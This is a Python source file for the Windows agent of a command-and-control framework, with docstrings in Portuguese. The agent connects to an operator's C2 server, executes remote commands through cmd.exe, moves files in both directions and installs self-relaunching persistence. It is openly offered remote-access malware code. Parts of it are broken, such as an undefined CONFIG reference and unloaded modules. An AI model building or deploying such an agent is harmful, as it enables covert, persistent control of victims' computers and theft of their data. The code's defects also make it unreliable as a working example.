#!/usr/bin/env python3
"""
C2 Framework - Windows Agent Implementation (Python for cross-platform dev)
Concrete implementation of BaseAgent for Windows
Note: Production Windows agent should be compiled (PyInstaller) or native (C#/Go/Rust)
"""
import abc
import asyncio
import os
import platform
import subprocess
import sys
import tempfile
from pathlib import Path
from typing import Dict, Any, Optional

sys.path.insert(0, str(Path(__file__).parent.parent.parent))

from agent_base import BaseAgent, AgentConfig, ModuleResult

# Windows modules would be imported here
# from modules.windows.sysenum import module as sysenum_module
# from modules.windows.creds import module as creds_module
# etc.


class WindowsAgent(BaseAgent):
    """Agente C2 para Windows."""

    def __init__(self, config: AgentConfig):
        super().__init__(config)
        self._load_modules()

    def _load_modules(self):
        """Carrega módulos Windows."""
        # Modules would be loaded here
        pass

    async def install_persistence(self, method: str = None) -> bool:
        """Instala persistência no Windows."""
        method = method or CONFIG.persistence.windows_method
        payload = f"pythonw.exe {sys.argv[0]}"

        try:
            result = await self.execute_module("persist", {"action": "install", "method": method, "payload": payload})
            return result.success
        except Exception:
            return False

    async def remove_persistence(self) -> bool:
        """Remove persistência."""
        method = CONFIG.persistence.windows_method
        try:
            result = await self.execute_module("persist", {"action": "remove", "method": method})
            return result.success
        except Exception:
            return False

    async def check_persistence(self) -> bool:
        """Verifica se persistência está ativa."""
        try:
            result = await self.execute_module("persist", {"action": "enum"})
            return result.success
        except Exception:
            return False

    async def _download_file(self, path: str) -> Dict[str, Any]:
        """Download arquivo com path confinement."""
        import base64

        # Normalize path
        target_path = os.path.normpath(path)

        # Confinar a diretórios permitidos
        allowed_bases = [
            os.environ.get("TEMP", "C:\\Temp"),
            os.environ.get("TMP", "C:\\Temp"),
            os.path.join(os.environ.get("USERPROFILE", ""), "AppData", "Local", "Temp"),
        ]

        allowed = False
        for base in allowed_bases:
            if target_path.startswith(base):
                allowed = True
                break

        if not allowed:
            return {"error": "Path not allowed: path traversal attempt"}

        try:
            if not os.path.exists(target_path):
                return {"error": "File not found"}

            if not os.path.isfile(target_path):
                return {"error": "Not a file"}

            size = os.path.getsize(target_path)
            if size > 100 * 1024 * 1024:
                return {"error": "File too large"}

            with open(target_path, "rb") as f:
                content = f.read()

            return {
                "path": target_path,
                "size": size,
                "content_b64": base64.b64encode(content).decode(),
            }
        except Exception as e:
            return {"error": str(e)}

    async def _upload_file(self, path: str, data: str) -> Dict[str, Any]:
        """Upload arquivo com path confinement."""
        import base64

        target_path = os.path.normpath(path)

        allowed_bases = [
            os.environ.get("TEMP", "C:\\Temp"),
            os.environ.get("TMP", "C:\\Temp"),
            os.path.join(os.environ.get("USERPROFILE", ""), "AppData", "Local", "Temp"),
        ]

        allowed = False
        for base in allowed_bases:
            if target_path.startswith(base):
                allowed = True
                break

        if not allowed:
            return {"error": "Path not allowed: path traversal attempt"}

        try:
            content = base64.b64decode(data)

            os.makedirs(os.path.dirname(target_path), exist_ok=True)

            with open(target_path, "wb") as f:
                f.write(content)

            return {"path": target_path, "size": len(content), "success": True}
        except Exception as e:
            return {"error": str(e)}

    async def _interactive_shell(self, cmd: str) -> Dict[str, Any]:
        """Shell interativo via cmd.exe."""
        return await self._exec_command(cmd, shell=True)


def create_agent_config(server_host: str, server_port: int, agent_id: int,
                        ca_pem: str, cert_pem: str, key_pem: str,
                        hmac_key: bytes, session_key: bytes) -> AgentConfig:
    """Factory para criar configuração do agente."""
    return AgentConfig(
        agent_id=agent_id,
        server_host=server_host,
        server_port=server_port,
        cert_pem=cert_pem,
        key_pem=key_pem,
        ca_pem=ca_pem,
        hmac_key=hmac_key,
        session_key=session_key,
    )


async def main():
    """Entry point."""
    import argparse

    parser = argparse.ArgumentParser(description="C2 Windows Agent")
    parser.add_argument("--server", required=True, help="C2 server host:port")
    parser.add_argument("--cert", required=True, help="Agent certificate PEM file")
    parser.add_argument("--key", required=True, help="Agent private key PEM file")
    parser.add_argument("--ca", required=True, help="CA certificate PEM file")
    parser.add_argument("--agent-id", type=int, default=1, help="Agent ID")
    args = parser.parse_args()

    server_host, server_port = args.server.split(":")
    server_port = int(server_port)

    with open(args.cert, "r") as f:
        cert_pem = f.read()
    with open(args.key, "r") as f:
        key_pem = f.read()
    with open(args.ca, "r") as f:
        ca_pem = f.read()

    from crypto import CRYPTO
    hmac_key = CRYPTO.generate_agent_key(args.agent_id)
    session_key = CRYPTO.generate_session_key(args.agent_id)

    config = create_agent_config(server_host, server_port, args.agent_id,
                                 ca_pem, cert_pem, key_pem, hmac_key, session_key)

    agent = WindowsAgent(config)

    if await agent.connect():
        await agent.process_commands()
    else:
        print("Failed to connect to C2 server")
        sys.exit(1)


if __name__ == "__main__":
    asyncio.run(main())